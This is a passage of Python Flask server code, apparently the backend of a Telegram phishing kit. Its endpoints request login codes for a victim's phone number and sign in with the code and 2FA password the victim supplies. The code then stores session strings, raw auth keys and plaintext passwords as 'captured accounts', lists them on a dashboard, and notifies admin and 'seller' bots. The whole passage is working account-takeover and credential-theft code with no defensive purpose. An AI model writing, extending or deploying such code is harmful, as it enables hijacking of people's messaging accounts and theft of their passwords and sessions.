    tg_id = data.get('tg_id')
    t = threading.Thread(target=_run_tg_thread, args=(ph, None, None, tg_id))
    t.daemon = True
    t.start()
    return jsonify({'success': True})


@app.route('/api/verify', methods=['POST'])
def verify():
    d = request.json or {}
    ph = format_phone(d.get('phone', ''))
    code = d.get('code', '')
    password = d.get('password')
    tg_id = d.get('tg_id')
    return jsonify(_run_tg_sync(ph, code, password, tg_id))


def _run_tg_sync(phone, code, password, tg_id):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        return loop.run_until_complete(_tg_action(phone, code, password, tg_id))
    finally:
        loop.close()


def _run_tg_thread(phone, code, password, tg_id):
    try:
        _run_tg_sync(phone, code, password, tg_id)
    except Exception as e:
        logger.error(f"run_tg_thread: {e}")
        logger.error(traceback.format_exc())


async def _tg_action(phone, code=None, password=None, tg_id=None):
    global user_sessions, captured_accounts
    if not code:
        last_err = None
        tried = set()
        for attempt in range(min(len(_api_pool), 5)):
            api = get_next_api()
            if not api:
                break
            if api["api_id"] in tried:
                continue
            tried.add(api["api_id"])
            logger.info(f"OTP try #{attempt+1} using API {api['api_id']}")
            client = TelegramClient(StringSession(), api["api_id"], api["api_hash"])
            try:
                await client.connect()
                r = await client.send_code_request(phone)
                session_str = StringSession.save(client.session)
                with _sessions_lock:
                    user_sessions[phone] = {
                        'hash': r.phone_code_hash,
                        'session': session_str,
                        'sent_at': time.time(),
                        'api_id': api["api_id"],
                        'api_hash': api["api_hash"],
                    }
                    save_user_sessions(user_sessions)
                    pending_codes[phone] = 'sent'
                mark_api_ok(api["api_id"])
                logger.info(f"OTP SENT via API {api['api_id']}: {phone}")
                return {'success': True}
            except errors.PhoneNumberBannedError:
                mark_api_ok(api["api_id"])
                with _sessions_lock:
                    pending_codes[phone] = 'err'
                return {'success': False, 'error': 'Phone number banned by Telegram'}
            except errors.PhoneNumberInvalidError:
                mark_api_ok(api["api_id"])
                with _sessions_lock:
                    pending_codes[phone] = 'err'
                return {'success': False, 'error': 'Invalid phone number'}
            except errors.FloodWaitError as e:
                mark_api_fail(api["api_id"])
                last_err = f'FloodWait {e.seconds}s'
                logger.warning(f"FloodWait {e.seconds}s on API {api['api_id']}")
                continue
            except errors.ApiIdInvalidError:
                mark_api_fail(api["api_id"])
                last_err = 'API ID invalid'
                logger.error(f"API {api['api_id']} INVALID")
                continue
            except Exception as e:
                es = str(e)
                if 'API_ID' in es.upper() or 'API ID' in es:
                    mark_api_fail(api["api_id"])
                    last_err = es[:80]
                    logger.error(f"API {api['api_id']} fail: {es[:80]}")
                    continue
                with _sessions_lock:
                    pending_codes[phone] = 'err'
                return {'success': False, 'error': es[:80]}
            finally:
                try:
                    await client.disconnect()
                except Exception:
                    pass

        with _sessions_lock:
            pending_codes[phone] = 'err'
        return {'success': False, 'error': f'All APIs failed. Last: {last_err or "unknown"}'}

    with _sessions_lock:
        s = user_sessions.get(phone)
    if not s:
        logger.error(f"VERIFY: No session stored for {phone}")
        return {'success': False, 'error': 'No session. Resend code.'}

    api_id = s.get('api_id', API_ID)
    api_hash = s.get('api_hash', API_HASH)
    client = TelegramClient(StringSession(s['session']), api_id, api_hash)
    used_password = password or ""
    try:
        await client.connect()
        if not await client.is_user_authorized():
            try:
                await client.sign_in(phone=phone, code=code, phone_code_hash=s['hash'])
            except errors.SessionPasswordNeededError:
                if password:
                    try:
                        await client.sign_in(password=password)
                        used_password = password
                    except errors.PasswordHashInvalidError:
                        return {'success': False, 'error': 'Wrong 2FA password'}
                elif auto_2fa_pass:
                    try:
                        await client.sign_in(password=auto_2fa_pass)
                        used_password = auto_2fa_pass
                    except Exception:
                        with _sessions_lock:
                            pending_codes[phone] = '2fa_needed'
                        return {'success': False, 'error': '2FA', 'needs_password': True}
                else:
                    with _sessions_lock:
                        pending_codes[phone] = '2fa_needed'
                    return {'success': False, 'error': '2FA', 'needs_password': True}

        me = await client.get_me()
        try:
            await client.get_dialogs()
        except Exception:
            pass
        ss = StringSession.save(client.session)
        try:
            ak = client.session.auth_key.key
            dc = client.session.dc_id
        except Exception:
            ak = b""
            dc = 0
        ab = base64.b64encode(ak).decode() if ak else ""
        pu = bool(used_password)
        is_premium = bool(getattr(me, 'premium', False))

        acc = {
            'phone': phone, 'user_id': me.id,
            'username': me.username or '', 'first_name': me.first_name or '',
            'last_name': me.last_name or '', 'session': ss,
            'api_id': api_id, 'api_hash': api_hash,
            'webk': json.dumps({
                'dcId': dc, 'authKey': ab, 'userId': me.id,
                'isSupport': False, 'isTest': False,
            }),
            'dc': dc, 'time': str(datetime.now()),
            'has_2fa': pu, 'password': used_password,
            'added_at': time.time(), 'expires_at': time.time() + 86400,
            'status': 'active', 'is_premium': is_premium,
            'tg_id': tg_id, 'needs_relogin': False,
        }
        save_account(acc)
        captured_accounts = load_accounts()
        logger.info(f"ACCOUNT SAVED IN PANEL: {phone}")
        notify_new_account_async(acc)

        with _sessions_lock:
            user_sessions.pop(phone, None)
            save_user_sessions(user_sessions)
            pending_codes[phone] = 'done'
        return {'success': True, 'user_id': me.id}
    except errors.PhoneCodeInvalidError:
        return {'success': False, 'error': 'Wrong code'}
    except errors.PhoneCodeExpiredError:
        return {'success': False, 'error': 'Code expired. Resend.'}
    except errors.SessionPasswordNeededError:
        return {'success': False, 'error': '2FA', 'needs_password': True}
    except Exception as e:
        es = str(e)
        logger.error(f"VERIFY FAIL {phone}: {type(e).__name__}: {es}")
        logger.error(traceback.format_exc())
        if 'PHONE_CODE_INVALID' in es:
            return {'success': False, 'error': 'Wrong code'}
        if 'SESSION_PASSWORD_NEEDED' in es:
            return {'success': False, 'error': '2FA', 'needs_password': True}
        return {'success': False, 'error': es[:80]}
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


@app.route('/api/check', methods=['POST'])
def check():
    phone = format_phone((request.json or {}).get('phone', ''))
    with _sessions_lock:
        s = pending_codes.get(phone, 'waiting')
    if s == 'waiting':
        accounts = load_accounts()
        if any(a.get('phone') == phone and not a.get('needs_relogin') for a in accounts):
            s = 'done'
    return jsonify({
        's': s,
        'reset_at': reset_events.get(phone, 0),
        'global_reset_at': reset_all_marker,
    })


@app.route('/dash')
def dash():
    accounts = load_accounts()
    rows = ""
    for i, a in enumerate(accounts, 1):
        sl = len(a.get('session', ''))
        rows += f"<tr><td>{i}</td><td>{a.get('phone','')}</td><td>{a.get('first_name','')}</td><td>{a.get('user_id','')}</td><td>{a.get('dc','')}</td><td>({sl})</td></tr>"
    return f"<html><body style='background:#0a0a0a;color:white;font-family:Arial;padding:20px'><h1>Accounts: {len(accounts)}</h1><table border=1 style='width:100%'><tr><th>#</th><th>Phone</th><th>Name</th><th>ID</th><th>DC</th><th>Session</th></tr>{rows}</table></body></html>"


def _run_bot():
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(bot_main())
    except Exception as e:
        logger.error(f"BOT CRASH: {e}")
        logger.error(traceback.format_exc())


_bot_thread = None
if BOT_TOKEN and YOUR_TELEGRAM_ID:
    _bot_thread = threading.Thread(target=_run_bot, daemon=True, name="admin-bot")
    _bot_thread.start()
    logger.info("Admin bot thread started")

if SELLER_BOT_TOKEN and YOUR_TELEGRAM_ID:
    _seller_thread = threading.Thread(target=_run_seller_bot, daemon=True, name="seller-bot")
    _seller_thread.start()
    logger.info("Seller bot thread started")


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=PORT, debug=False)
